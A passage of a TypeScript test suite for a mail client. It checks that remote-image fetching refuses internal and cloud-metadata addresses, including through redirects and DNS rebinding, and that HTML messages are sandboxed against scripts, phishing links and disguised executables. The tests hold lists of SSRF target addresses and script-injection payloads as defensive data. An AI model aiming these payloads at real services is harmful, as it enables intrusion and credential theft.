    m.request = (...args: unknown[]) => {
      attempts++;
      return originals[index].apply(m, args);
    };
  });
  try {
    return { value: await run(), attempts };
  } finally {
    modules.forEach((m, index) => (m.request = originals[index]));
  }
}

test('addresses inside the local network are refused before any connection is opened', async () => {
  const mock = await pictures();
  const port = mock.port;
  const before = mock.requests.length;
  // The check on the test itself: with the permission of the tests the picture is there, and the watcher sees the request.
  const control = await watchingRequests(() => fetchRemoteImage(`http://127.0.0.1:${port}/ok.png`, { allowPrivate: true }));
  assert(control.value !== null && control.attempts === 1, 'with private addresses allowed the picture is fetched');
  equal(mock.requests.length, before + 1, 'and the server sees the request');

  const refused = [
    `http://127.0.0.1:${port}/ok.png`,
    `http://127.1:${port}/ok.png`,
    `http://2130706433:${port}/ok.png`,
    `http://0x7f.0.0.1:${port}/ok.png`,
    `http://0177.0.0.1:${port}/ok.png`,
    `http://0.0.0.0:${port}/ok.png`,
    `http://localhost:${port}/ok.png`,
    `http://LOCALHOST:${port}/ok.png`,
    `http://printer.localhost:${port}/ok.png`,
    `http://[::1]:${port}/ok.png`,
    `http://[::ffff:127.0.0.1]:${port}/ok.png`,
    `http://[::ffff:7f00:1]:${port}/ok.png`,
    `http://[::]:${port}/ok.png`,
    'http://10.0.0.1/a.png',
    'http://10.255.255.254:8080/a.png',
    'http://172.16.5.4/a.png',
    'http://192.168.1.1/admin/logo.png',
    'http://169.254.169.254/latest/meta-data/',
    'http://100.64.1.1/a.png',
    'https://192.168.178.1/a.png',
    'http://[fe80::1]/a.png',
    'http://[fd00::1234]/a.png',
    'http://router.lan/a.png',
    'http://nas.local/a.png',
    'http://db.internal/a.png',
    'https://intranet.corp.internal/a.png',
  ];
  const watched = await watchingRequests(async () => {
    const results: unknown[] = [];
    for (const url of refused) results.push(await fetchRemoteImage(url, { timeoutMs: 1500 }));
    // A redirect is fetched by the very same function, with the same options – a hop to the local network ends there.
    for (const hops of [1, 2, 3, 4]) results.push(await fetchRemoteImage(`http://127.0.0.1:${port}/ok.png`, {}, hops));
    results.push(await fetchRemoteImage(`http://192.168.1.1/a.png`, { allowPrivate: false, timeoutMs: 1500 }, 1));
    return results;
  });
  deepEqual(watched.value, Array(refused.length + 5).fill(null), 'none of them yields a picture');
  equal(watched.attempts, 0, 'and not a single connection was attempted');
  equal(mock.requests.length, before + 1, 'the server saw nothing');
  // Things that are no web addresses at all.
  const others = await watchingRequests(async () => {
    const results: unknown[] = [];
    for (const url of ['', 'not a url', 'ftp://example.org/a.png', 'file:///C:/Windows/win.ini', `data:image/png;base64,${PNG.toString('base64')}`, 'javascript:alert(1)', 'mailfish-view://contact/x', '//example.org/a.png', 'http://', 'https://']) results.push(await fetchRemoteImage(url, { allowPrivate: true }));
    return results;
  });
  deepEqual(others.value, Array(10).fill(null), 'other kinds of addresses yield nothing');
  equal(others.attempts, 0, 'without a connection');
});

test('a public name that resolves to the local network is refused when the connection is made', async () => {
  const mock = await pictures();
  const name = 'pictures.rebind-attacker.example';
  const original = dns.lookup;
  const looked: string[] = [];
  // The name service of this test: the attacker's name points at 127.0.0.1.
  (dns as unknown as { lookup: unknown }).lookup = (hostname: string, options: unknown, callback?: unknown): void => {
    const done = (typeof options === 'function' ? options : callback) as (err: Error | null, address: unknown, family?: number) => void;
    const all = typeof options === 'object' && options !== null && (options as { all?: boolean }).all === true;
    looked.push(hostname);
    if (hostname !== name) return void process.nextTick(() => done(Object.assign(new Error(`getaddrinfo ENOTFOUND ${hostname}`), { code: 'ENOTFOUND' }), undefined));
    process.nextTick(() => (all ? done(null, [{ address: '127.0.0.1', family: 4 }]) : done(null, '127.0.0.1', 4)));
  };
  try {
    const before = mock.requests.length;
    const control = await fetchRemoteImage(`http://${name}:${mock.port}/ok.png`, { allowPrivate: true, timeoutMs: 3000 });
    assert(control !== null, 'the name really leads to the local server (seen with private addresses allowed)');
    equal(mock.requests.length, before + 1, 'which answered');
    equal(mock.requests[before].headers.host, `${name}:${mock.port}`, 'under the public name');
    equal(await fetchRemoteImage(`http://${name}:${mock.port}/ok.png`, { timeoutMs: 3000 }), null, 'without that permission the same address yields nothing');
    equal(mock.requests.length, before + 1, 'and no request reaches the local server');
    assert(looked.filter((h) => h === name).length >= 2, 'the name was resolved both times – the refusal comes from the address it resolved to');
    // Through a redirect it is the same check.
    equal(await fetchRemoteImage(`http://${name}:${mock.port}/hop/1`, { timeoutMs: 3000 }, 1), null, 'a redirect step to such a name is refused');
    equal(mock.requests.length, before + 1, 'again without a request');
  } finally {
    dns.lookup = original;
  }
});

interface FakeAnswer {
  status: number;
  headers?: Record<string, string>;
  body?: Buffer;
}

/**
 * Replaces the network for the time of `run`: every HTTP(S) request the program makes is answered by
 * `answer` (null: the host does not exist) and listed in `asked`. Nothing leaves the process, so servers
 * "on the internet" can be played without one.
 */
async function withFakeWeb<T>(answer: (url: URL) => FakeAnswer | null, run: (asked: string[]) => Promise<T>): Promise<T> {
  const asked: string[] = [];
  const modules = [http, https] as unknown as { request: unknown }[];
  const originals = modules.map((m) => m.request);
  const fake = (target: URL | string, _options: unknown, callback: (response: unknown) => void): EventEmitter => {
    const url = new URL(String(target));
    asked.push(url.toString());
    const request = Object.assign(new EventEmitter(), {
      destroy: (): void => undefined,
      end: (): void => {
        setImmediate(() => {
          const reply = answer(url);
          if (!reply) return void request.emit('error', Object.assign(new Error(`getaddrinfo ENOTFOUND ${url.hostname}`), { code: 'ENOTFOUND' }));
          callback(Object.assign(Readable.from(reply.body ? [reply.body] : []), { statusCode: reply.status, headers: reply.headers ?? {} }));
        });
      },
    });
    return request;
  };
  modules.forEach((m) => (m.request = fake));
  try {
    return await run(asked);
  } finally {
    modules.forEach((m, index) => (m.request = originals[index]));
  }
}

test('a server on the internet cannot send the proxy into the local network', async () => {
  const picture: FakeAnswer = { status: 200, headers: { 'content-type': 'image/png' }, body: PNG };
  const inside = [
    'http://127.0.0.1/admin/logo.png',
    'http://127.0.0.1:8080/',
    'http://localhost/server-status',
    'http://[::1]/x.png',
    'http://[::ffff:127.0.0.1]/x.png',
    'http://[::127.0.0.1]/x.png',
    'http://[0:0:0:0:0:0:0:1]/x.png',
    'http://2130706433/x.png',
    'http://0x7f.1/x.png',
    'http://10.0.0.8/x.png',
    'http://172.16.0.9/x.png',
    'http://192.168.178.1/login/logo.png',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'http://100.100.100.200/latest/meta-data/',
    'http://0.0.0.0/x.png',
    'http://[fd00::1]/x.png',
    'http://[fe80::1]/x.png',
    'http://printer.local/x.png',
    'http://fritz.box.lan/x.png',
    'http://build.corp.internal/x.png',
    'https://127.0.0.1/x.png',
    '//127.0.0.1/x.png',
  ];
  // A web that consists of one tracking host, a picture host, and whatever lives in the local network.
  const web = (target: (hop: string) => string) => (url: URL): FakeAnswer | null => {
    if (url.hostname === 'cdn.pictures.example') return picture;
    if (url.hostname !== 'click.tracker.example') return picture; // the local network answers everything
    if (url.pathname === '/direct.png') return picture;
    const hop = /^\/hop\/(\d)$/.exec(url.pathname);
    if (hop && hop[1] !== '0') return { status: 302, headers: { location: `/hop/${Number(hop[1]) - 1}` } };
    return { status: [301, 302, 303, 307, 308][asStatus++ % 5], headers: { location: target(url.pathname) } };
  };
  let asStatus = 0;

  // The checks on the test itself: this web answers, redirects are followed, and the local addresses would answer too.
  await withFakeWeb(web(() => 'https://cdn.pictures.example/real.png'), async (asked) => {
    const direct = await fetchRemoteImage('https://click.tracker.example/direct.png');
    assert(direct !== null && direct.content.equals(PNG), 'a picture from the internet is fetched');
    const redirected = await fetchRemoteImage('https://click.tracker.example/r');
    assert(redirected !== null && redirected.content.equals(PNG), 'a redirect to another host on the internet is followed');
    deepEqual(asked, ['https://click.tracker.example/direct.png', 'https://click.tracker.example/r', 'https://cdn.pictures.example/real.png'], 'with one request per step');
  });
  for (const address of inside.slice(0, 3)) {
    await withFakeWeb(web(() => address), async (asked) => {
      assert((await fetchRemoteImage('https://click.tracker.example/r', { allowPrivate: true })) !== null, `${address} would answer (seen with the permission of the tests)`);
      equal(asked.length, 2, 'after the redirect was followed');
    });
  }

  for (const address of inside) {
    for (const start of ['/r', '/hop/1', '/hop/3']) {
      await withFakeWeb(web(() => address), async (asked) => {
        const result = await fetchRemoteImage(`https://click.tracker.example${start}`, { timeoutMs: 2000 });
        equal(result, null, `a redirect to ${address} yields nothing`);
        const steps = start === '/r' ? 1 : Number(start.slice(-1)) + 1;
        equal(asked.length, steps, `${address}: only the tracker itself was asked (${start})`);
        assert(asked.every((url) => url.startsWith('https://click.tracker.example/')), `${address}: no request went to the local network`);
      });
    }
  }
  // Other things a redirect may name.
  for (const location of ['file:///C:/Windows/win.ini', 'javascript:alert(1)', `data:image/png;base64,${PNG.toString('base64')}`, 'ftp://cdn.pictures.example/a.png', 'mailfish-view://contact/x', 'gopher://127.0.0.1:25/', 'http://', '']) {
    await withFakeWeb(web(() => location), async (asked) => {
      equal(await fetchRemoteImage('https://click.tracker.example/r'), null, `a redirect to "${location.slice(0, 30)}" yields nothing`);
      equal(asked.length, 1, 'and no further request');
    });
  }
});

test('a view fetches each allowed picture once, on demand', async () => {
  const mock = await pictures();
  const viewer = new Viewer({ allowPrivate: true });
  const token = sampleView(viewer, [`${mock.origin}/ok.png?view`, `${mock.origin}/lying.png`, `${mock.origin}/vector.svg`, `${mock.origin}/missing.png`, 'file:///C:/Windows/win.ini']);
  const before = mock.requests.length;
  const at = (index: number | string): string => `${VIEW_SCHEME}://${token}/img/${index}`;
  equal(mock.requests.length, before, 'creating the view fetches nothing');
  const first = await get(viewer, at(0));
  deepEqual([first.status, first.type, first.bytes.equals(PNG)], [200, 'image/png', true], 'the picture comes through the proxy');
  equal(first.headers.get('content-security-policy'), VIEW_CSP, 'with the policy of the sandbox');
  await get(viewer, at(0));
  await Promise.all([get(viewer, at(0)), get(viewer, at(0))]);
  equal(mock.requests.filter((r) => r.url === '/ok.png?view').length, 1, 'asking again does not ask the server again');
  deepEqual([(await get(viewer, at(1))).status, (await get(viewer, at(2))).status, (await get(viewer, at(3))).status, (await get(viewer, at(4))).status], [404, 404, 404, 404], 'what is no picture is not passed on');
  deepEqual([(await get(viewer, at(5))).status, (await get(viewer, at('x'))).status, (await get(viewer, at(-1))).status], [404, 404, 404], 'only pictures that were allowed can be asked for');
  // The released program refuses the local network here too.
  const strict = new Viewer();
  const strictToken = sampleView(strict, [`${mock.origin}/ok.png?strict`]);
  equal((await get(strict, `${VIEW_SCHEME}://${strictToken}/img/0`)).status, 404, 'without the permission of the tests the local server is not asked');
  assert(!mock.requests.some((r) => r.url === '/ok.png?strict'), 'not even once');
});

/* ====================================================================== */
group('Opening messages');
/* ====================================================================== */

const OPEN: OpenOptions = { theme: { dark: false, bg: '#ffffff', text: '#111111', muted: '#666666', accent: '#0b6bcb', border: '#dddddd' }, darkReader: false, textSize: 14, collapseQuotes: true };

interface Part {
  headers: string[];
  body: Buffer;
}

const crlf = (text: string): Buffer => Buffer.from(text.replace(/\r?\n/g, '\r\n'), 'utf8');
const base64Lines = (data: Buffer): string => (data.toString('base64').match(/.{1,76}/g) ?? ['']).join('\r\n');

function leaf(type: string, body: string | Buffer, extra: string[] = []): Part {
  return { headers: [`Content-Type: ${type}`, ...extra], body: typeof body === 'string' ? crlf(body) : body };
}

function file(type: string, disposition: string, content: Buffer, extra: string[] = []): Part {
  return { headers: [`Content-Type: ${type}`, `Content-Disposition: ${disposition}`, 'Content-Transfer-Encoding: base64', ...extra], body: Buffer.from(base64Lines(content), 'latin1') };
}

let boundaries = 0;

function multipart(subtype: string, parts: Part[]): Part {
  const boundary = `=_mailfish_test_${++boundaries}`;
  const chunks: Buffer[] = [];
  for (const part of parts) chunks.push(Buffer.from(`--${boundary}\r\n${part.headers.join('\r\n')}\r\n\r\n`, 'latin1'), part.body, Buffer.from('\r\n', 'latin1'));
  chunks.push(Buffer.from(`--${boundary}--\r\n`, 'latin1'));
  return { headers: [`Content-Type: multipart/${subtype}; boundary="${boundary}"`], body: Buffer.concat(chunks) };
}

let messageCounter = 0;

function rawMail(part: Part, options: { subject?: string; from?: string; extra?: string[] } = {}): Buffer {
  const headers = [
    `From: ${options.from ?? '"Sender Person" <sender@example.net>'}`,
    'To: <me@example.org>',
    `Subject: ${options.subject ?? 'Test message'}`,
    'Date: Fri, 11 Dec 2026 10:00:00 +0000',
    `Message-ID: <unit-mail-${++messageCounter}@example.net>`,
    'MIME-Version: 1.0',
    ...(options.extra ?? []),
    ...part.headers,
  ];
  return Buffer.concat([Buffer.from(`${headers.join('\r\n')}\r\n\r\n`, 'latin1'), part.body]);
}

const mailbox = lazy(async () => {
  const engine = await unlockedEngine('mail');
  const account = await addAccount(engine);
  // A folder the engine knows as the junk folder.
  const folders = (engine.core.mail.session(account.id) as unknown as { folders: Map<string, FolderInfo> }).folders;
  folders.set('Junk', { accountId: account.id, path: 'Junk', name: 'Junk', delimiter: '/', parent: '', role: 'junk', flags: ['\\Junk'], subscribed: true, selectable: true, total: 0, unread: 0, cached: 0 });
  return { engine, account };
});

let uidCounter = 100;

async function deliver(raw: Buffer, folder = 'INBOX', flags: string[] = []): Promise<{ engine: Engine; ref: MessageRef }> {
  const { engine, account } = await mailbox();
  const ref = await seedMessage(engine, account.id, folder, ++uidCounter, raw, flags);
  return { engine, ref };
}

/** The document of a view, checked like every document of the sandbox. */
async function documentOf(engine: Engine, view: MessageView, what: string): Promise<{ body: string; seen: Seen }> {
  const page = await viewDocument(engine, view.url);
  equal(page.status, 200, `${what}: the document is there`);
  equal(page.type, 'text/html; charset=utf-8', `${what}: it is HTML in UTF-8`);
  equal(page.csp, VIEW_CSP, `${what}: it carries the policy of the sandbox`);
  const seen = assertInert(page.body, '', what, { document: true });
  return { body: page.body, seen };
}

/** What a browser would do with the document: ask for every picture it refers to. */
async function loadPictures(engine: Engine, body: string): Promise<Map<string, number>> {
  const statuses = new Map<string, number>();
  for (const url of new Set(body.match(/mailfish-view:\/\/[0-9a-f]{32}\/(?:img|cid|att)\/\d+/g) ?? [])) statuses.set(url, (await viewBytes(engine, url)).status);
  return statuses;
}

test('a plain text message', async () => {
  const text = `Hello Anna,

see https://example.org/docs?id=7&lang=en and write to help@example.org.
<script>alert('plain')</script> & <img src=x onerror=alert(1)>

> a quoted line
> a second quoted line

Bye`;
  const { engine, ref } = await deliver(rawMail(leaf('text/plain; charset=utf-8', text), { subject: 'Plain text only' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual(view.ref, ref, 'the view belongs to the message');
  assert(typeof view.id === 'string' && view.id.includes(String(ref.uid)), 'it has an id');
  equal(view.meta.subject, 'Plain text only', 'subject');
  deepEqual(view.meta.from, [{ name: 'Sender Person', address: 'sender@example.net' }], 'sender');
  deepEqual(view.meta.to, [{ name: '', address: 'me@example.org' }], 'recipient');
  equal(view.meta.date, Date.UTC(2026, 11, 11, 10, 0, 0), 'date');
  deepEqual([view.mode, view.hasHtml, view.hasText], ['text', false, true], 'it is shown as text');
  assert(/^[0-9a-f]{32}$/.test(view.token), 'the view has a random token');
  equal(view.url, `${VIEW_SCHEME}://${view.token}/`, 'and an address in the sandbox');
  deepEqual(view.attachments, [], 'no attachments');
  deepEqual([view.remoteImages, view.imagesLoaded, view.trackersBlocked], [0, false, 0], 'no pictures');
  deepEqual(view.removed, { scripts: 0, forms: 0, embeds: 0, styles: 0 }, 'nothing had to be removed from text');
  deepEqual(view.links.map((l) => l.url), ['https://example.org/docs?id=7&lang=en', 'mailto:help@example.org'], 'addresses in the text are links');
  deepEqual([view.listUnsubscribe, view.senderKnown, view.nameSpoof, view.receiptTo, view.role, view.folderName, view.accountName], [null, false, false, '', null, 'INBOX', 'Test account'], 'what is shown around the message');
  const { body, seen } = await documentOf(engine, view, 'plain text');
  includes(seen.text, `<script>alert('plain')</script> & <img src=x onerror=alert(1)>`, 'markup in the text is shown as text');
  includes(seen.text, 'Hello Anna,', 'the text is there');
  assert(seen.tags.includes('details') && seen.tags.includes('blockquote'), 'the quote is folded');
  includes(body, '<div class="mf-plain">', 'it is one block of preformatted text');
  deepEqual(await loadPictures(engine, body), new Map(), 'the document refers to no picture');
  // Asking for the HTML version of a message that has none gives the very same text view (also in a dark window).
  const dark = { ...OPEN, theme: { dark: true, bg: '#101010', text: '#eeeeee', muted: '#999999', accent: '#66aaff', border: '#333333' } };
  const usual = await engine.rpc('mail.open', ref, dark);
  const forced = await engine.rpc('mail.open', ref, { ...dark, mode: 'html' });
  equal(forced.mode, 'text', 'there is no HTML to show');
  const usualPage = (await viewDocument(engine, usual.url)).body;
  includes(usualPage, 'html{background:#101010;color:#eeeeee;color-scheme:dark;}', 'text is shown in the colours of the window');
  equal((await viewDocument(engine, forced.url)).body, usualPage, 'and asking for HTML changes nothing about it');
  // The same message as source.
  const source = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'source' });
  equal(source.mode, 'source', 'the source view');
  assert(source.token !== view.token, 'every view gets a new token');
  const sourceDoc = await documentOf(engine, source, 'source of plain text');
  includes(sourceDoc.seen.text, 'Subject: Plain text only\r\n'.replace('\r', ''), 'the source shows the headers');
  includes(sourceDoc.seen.text, 'Message-ID: <unit-mail-', 'all of them');
  await engine.rpc('mail.closeView', view.token);
  equal((await viewDocument(engine, view.url)).status, 404, 'a closed view is gone');
  equal((await viewDocument(engine, source.url)).status, 200, 'another view of the same message is not');
  await engine.rpc('mail.closeView', source.token);
});

test('an HTML message: the hostile parts are removed and reported', async () => {
  const probe = await httpMock((_request, response) => {
    response.writeHead(200, { 'Content-Type': 'image/png' });
    response.end(PNG);
  });
  const { engine, ref } = await deliver(rawMail(leaf('text/html; charset=utf-8', phishingHtml(probe.origin)), { subject: 'Your access will be suspended', from: '"service@hansabank.example" <billing@mail-hansabank.example>' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual([view.mode, view.hasHtml, view.hasText], ['html', true, false], 'it is shown as HTML');
  deepEqual(view.removed, { scripts: 1, forms: 4, embeds: 5, styles: 1 }, 'what was removed is reported to the window');
  deepEqual([view.remoteImages, view.imagesLoaded, view.trackersBlocked], [1, false, 1], 'one remote picture (not loaded), one tracker');
  deepEqual(view.links, [{ url: `${probe.origin}/login.php?session=7f2c&next=verify`, text: 'https://www.hansabank.example/secure/login', mismatch: true }], 'the lying link is marked');
  equal(view.nameSpoof, true, 'the sender name shows an address that is not the real one');
  const { body, seen } = await documentOf(engine, view, 'phishing message');
  assertRaw(body.replace(/<style>[\s\S]*?<\/style>/g, '').replace(/<meta [^>]*>/g, ''), 'phishing message');
  includes(seen.text, 'Your access to online banking will be suspended', 'the text is readable');
  equal(body.split(`127.0.0.1:${probe.port}`).length - 1, 1, 'the address of the attacker is only in the visible link');
  deepEqual(await loadPictures(engine, body), new Map(), 'the document refers to no picture at all');
  equal(probe.requests.length, 0, 'opening the message contacted nobody');

  // The reader allows pictures for this one view.
  const allowed = await engine.rpc('mail.open', ref, { ...OPEN, loadImages: true });
  equal(allowed.imagesLoaded, true, 'pictures are loaded now');
  const allowedDoc = await documentOf(engine, allowed, 'phishing message with pictures');
  equal(probe.requests.length, 0, 'preparing the document still contacts nobody');
  const loaded = await loadPictures(engine, allowedDoc.body);
  deepEqual([...loaded.entries()], [[`${VIEW_SCHEME}://${allowed.token}/img/0`, 200]], 'the browser asks the sandbox for one picture');
  deepEqual(probe.requests.map((r) => r.url), ['/background.png'], 'which is the only thing fetched from the sender – no script, frame, form, style sheet, font, pixel or redirect');
  deepEqual(Object.keys(probe.requests[0].headers).sort(), ['accept', 'accept-encoding', 'connection', 'host', 'user-agent'], 'and the request says nothing about the reader');

  // The text and source views of the same message.
  const asText = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'text' });
  equal(asText.mode, 'text', 'it can be read as text');
  const textDoc = await documentOf(engine, asText, 'phishing message as text');
  includes(textDoc.seen.text, 'Dear customer,', 'the text of the HTML');
  excludes(textDoc.seen.text, /pwned|script-ran|<script|@import/, 'without scripts and style sheets');
  deepEqual([asText.remoteImages, asText.trackersBlocked], [0, 0], 'text has no pictures');
  const asSource = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'source', loadImages: true });
  const sourceDoc = await documentOf(engine, asSource, 'phishing message as source');
  deepEqual(sourceDoc.seen.tags.filter((tag) => !['html', 'head', 'meta', 'style', 'body'].includes(tag)), ['div'], 'the source is one block of text');
  includes(sourceDoc.seen.text, `<script>document.title = 'pwned';`, 'in which the script can be read');
  includes(sourceDoc.seen.text, `<iframe src="${probe.origin}/frame" width="1" height="1"></iframe>`, 'like everything else');
  includes(sourceDoc.body, '&lt;script&gt;document.title = &#39;pwned&#39;;', 'because it is escaped');
  deepEqual(await loadPictures(engine, sourceDoc.body), new Map(), 'the source refers to no picture');
  equal(probe.requests.length, 1, 'and none of these views contacted the sender again');
  for (const token of [view.token, allowed.token, asText.token, asSource.token]) await engine.rpc('mail.closeView', token);
});

test('a message with a text and an HTML version', async () => {
  const both = multipart('alternative', [leaf('text/plain; charset=utf-8', 'TEXT-PART-MARKER the plain version\nwith a second line'), leaf('text/html; charset=utf-8', `<p>HTML-PART-MARKER the <b>rich</b> version</p><script>alert('source')</script>`)]);
  const { engine, ref } = await deliver(rawMail(both, { subject: 'Two versions' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual([view.mode, view.hasHtml, view.hasText], ['html', true, true], 'HTML is shown by default');
  equal(view.removed.scripts, 1, 'without its script');
  const html = await documentOf(engine, view, 'alternative, HTML');
  includes(html.seen.text, 'HTML-PART-MARKER the rich version', 'the HTML version');
  excludes(html.seen.text, 'TEXT-PART-MARKER', 'not the text version');
  const asText = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'text' });
  const textDoc = await documentOf(engine, asText, 'alternative, text');
  equal(asText.mode, 'text', 'the text version on request');
  includes(textDoc.seen.text, 'TEXT-PART-MARKER the plain version\nwith a second line', 'the text version');
  excludes(textDoc.seen.text, 'HTML-PART-MARKER', 'not the HTML version');
  await engine.rpc('settings.update', { reading: { preferPlainText: true } });
  equal((await engine.rpc('mail.open', ref, OPEN)).mode, 'text', 'or always, when plain text is preferred');
  equal((await engine.rpc('mail.open', ref, { ...OPEN, mode: 'html' })).mode, 'html', 'HTML can still be asked for');
  await engine.rpc('settings.update', { reading: { preferPlainText: false } });
  const source = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'source' });
  const sourceDoc = await documentOf(engine, source, 'alternative, source');
  for (const marker of ['TEXT-PART-MARKER', 'HTML-PART-MARKER', 'Content-Type: multipart/alternative; boundary=', `<script>alert('source')</script>`, 'Subject: Two versions']) includes(sourceDoc.seen.text, marker, `the source contains ${marker}`);
  deepEqual(source.removed, { scripts: 0, forms: 0, embeds: 0, styles: 0 }, 'nothing is removed from the source – it is only shown as text');
  // A mode that does not exist falls back to the default.
  equal((await engine.rpc('mail.open', ref, { ...OPEN, mode: 'raw' as never })).mode, 'html', 'an unknown mode is ignored');
  // Colours from the window that are no colours are replaced.
  const themed = await engine.rpc('mail.open', ref, { ...OPEN, mode: 'text', theme: { dark: true, bg: '#101010;}</style><script>alert(1)</script>', text: 'url(https://evil.example/)', muted: '#666', accent: 'red', border: '' }, textSize: 1e9 });
  const themedDoc = await documentOf(engine, themed, 'hostile theme');
  excludes(themedDoc.body, /evil\.example|alert\(1\)/, 'a hostile theme injects nothing');
  includes(themedDoc.body, 'html{background:#ffffff;color:#1b1b1b;', 'the defaults are used');
});

test('pictures that travel inside the message', async () => {
  const html =
    '<p>Logo: <img src="cid:logo@mailfish.test" alt="Logo" width="64"></p>' +
    '<p><img src="cid:missing@mailfish.test" alt="Gone"></p>' +
    '<p><img src="cid:page@mailfish.test" alt="Not a picture"></p>' +
    '<p><img src="cid:vector@mailfish.test" alt="Drawing"></p>' +
    '<p><img src="CID:photo@mailfish.test" alt="Photo"></p>' +
    '<p><img src="cid:scan@mailfish.test" alt="Scan"></p>' +
    '<p><img src="cid:logo%40mailfish.test" alt="Logo again"></p>';
  const tiff = Buffer.from([0x49, 0x49, 0x2a, 0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00]);
  const related = multipart('related', [
    leaf('text/html; charset=utf-8', html),
    file('image/png; name="logo.png"', 'inline; filename="logo.png"', PNG, ['Content-ID: <logo@mailfish.test>']),
    file('application/pdf; name="page.pdf"', 'inline; filename="page.pdf"', Buffer.from('%PDF-1.4 <script>alert(1)</script>'), ['Content-ID: <page@mailfish.test>']),
    file('image/svg+xml; name="vector.svg"', 'inline; filename="vector.svg"', SVG_BYTES, ['Content-ID: <vector@mailfish.test>']),
    // Many programs call a JPEG "image/jpg".
    file('image/jpg; name="photo.jpg"', 'inline; filename="photo.jpg"', JPEG, ['Content-ID: <photo@mailfish.test>']),
    file('image/tiff; name="scan.tif"', 'inline; filename="scan.tif"', tiff, ['Content-ID: <scan@mailfish.test>']),
    file('image/png; name="unused.png"', 'inline; filename="unused.png"', PNG, ['Content-ID: <unused@mailfish.test>']),
  ]);
  const mixed = multipart('mixed', [related, file('application/pdf; name="terms.pdf"', 'attachment; filename="terms.pdf"', Buffer.from('%PDF-1.4 test'))]);
  const { engine, ref } = await deliver(rawMail(mixed, { subject: 'Inline pictures' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual(
    view.attachments.map((a) => [a.filename, a.mimeType, a.inline, a.contentId, a.risky, a.size]),
    [
      ['logo.png', 'image/png', true, 'logo@mailfish.test', false, PNG.length],
      ['page.pdf', 'application/pdf', false, 'page@mailfish.test', false, 34],
      ['vector.svg', 'image/svg+xml', false, 'vector@mailfish.test', true, SVG_BYTES.length],
      ['photo.jpg', 'image/jpg', true, 'photo@mailfish.test', false, JPEG.length],
      ['scan.tif', 'image/tiff', false, 'scan@mailfish.test', false, tiff.length],
      ['unused.png', 'image/png', false, 'unused@mailfish.test', false, PNG.length],
      ['terms.pdf', 'application/pdf', false, '', false, 13],
    ],
    'only pictures the message shows – and the sandbox can show – are "inline"; everything else is a file the reader can get at',
  );
  deepEqual([view.remoteImages, view.trackersBlocked, view.imagesLoaded], [0, 0, false], 'inline pictures are not remote pictures');
  const { body, seen } = await documentOf(engine, view, 'inline pictures');
  const sources = seen.attributes.filter((a) => a.name === 'src').map((a) => a.value);
  deepEqual(sources, [0, 1, 2].map((n) => `${VIEW_SCHEME}://${view.token}/cid/${n}`), 'the pictures are addressed inside the sandbox');
  for (const [alt, why] of [['Gone', 'a missing picture'], ['Not a picture', 'a part that is no picture'], ['Drawing', 'an SVG, which could carry a script'], ['Scan', 'a kind of picture the sandbox cannot show']]) includes(body, `<span class="mf-blocked">${alt}</span>`, `${why} is a placeholder`);
  const logo = await viewBytes(engine, sources[0]);
  deepEqual([logo.status, logo.type, logo.bytes.equals(PNG)], [200, 'image/png', true], 'the logo is served');
  const photo = await viewBytes(engine, sources[1]);
  deepEqual([photo.status, photo.type, photo.bytes.equals(JPEG)], [200, 'image/jpeg', true], 'a JPEG is served as what its bytes are, whatever name its type was given');
  const again = await viewBytes(engine, sources[2]);
  deepEqual([again.status, again.bytes.equals(PNG)], [200, true], 'a Content-ID written percent-encoded (RFC 2392) finds its picture');
  equal((await viewBytes(engine, `${VIEW_SCHEME}://${view.token}/cid/3`)).status, 404, 'there is no fourth inline picture');
  deepEqual(await loadPictures(engine, body), new Map(sources.map((url) => [url, 200])), 'every picture the document refers to is there');

  // "Save all" saves what the reader lists – no more, no less.
  const listed = view.attachments.filter((a) => !a.inline).map((a) => a.filename);
  deepEqual(listed, ['page.pdf', 'vector.svg', 'scan.tif', 'unused.png', 'terms.pdf'], 'the files the reader lists');
  const dir = await tempDir('inline');
  engine.dialog.folder = dir;
  equal(await engine.rpc('mail.saveAllAttachments', ref), listed.length, 'all of them are saved');
  deepEqual((await fs.readdir(dir)).sort(), [...listed].sort(), 'under their names');
  assert((await fs.readFile(path.join(dir, 'vector.svg'))).equals(SVG_BYTES), 'unchanged');
  engine.dialog.folder = null;
  await engine.rpc('mail.closeView', view.token);
});

test('a program cannot hide among the pictures of a message', async () => {
  // A program dressed as one of the message's pictures: inside multipart/related, with a Content-ID, even referred to
  // by the text. The reader, the paper clip and the filter rules must all see the same file.
  const html = '<p><img src="cid:logo@mailfish.test" alt="Logo"></p><p><img src="cid:tool@mailfish.test" alt="Picture"></p>';
  const related = multipart('related', [
    leaf('text/html; charset=utf-8', html),
    file('image/png; name="logo.png"', 'inline; filename="logo.png"', PNG, ['Content-ID: <logo@mailfish.test>']),
    file('application/x-msdownload; name="update.exe"', 'inline; filename="update.exe"', Buffer.from('MZ not really a program'), ['Content-ID: <tool@mailfish.test>']),
  ]);
  const { engine, ref } = await deliver(rawMail(related, { subject: 'A hidden program' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  deepEqual(view.attachments.map((a) => [a.filename, a.inline, a.risky]), [['logo.png', true, false], ['update.exe', false, true]], 'the reader lists the program as a file, and as a risky one');
  await engine.rpc('mail.closeView', view.token);

  const request: ListRequest = { view: { kind: 'folder', accountId: ref.accountId, folder: ref.folder }, query: '', scope: 'folder', sort: 'date', ascending: false, conversations: false, offset: 0, limit: 500 };
  const row = (await engine.rpc('mail.list', request)).rows.find((r) => r.ref.uid === ref.uid && r.ref.folder === ref.folder);
  equal(row?.attachments, 1, 'the paper clip counts the program and not the picture that is shown');

  const draft = (root: FilterRule['root']): FilterRule => ({ id: 'hidden-program', name: 'Programs', enabled: true, accountIds: [], root, actions: [{ type: 'junk' }], notes: '', matchCount: 0, createdAt: '2026-01-01T00:00:00.000Z', updatedAt: '2026-01-01T00:00:00.000Z' });
  const byName = await engine.rpc('filters.test', ref, draft(nodes('all', [condition('attachmentName', 'endsWith', '.exe')])));
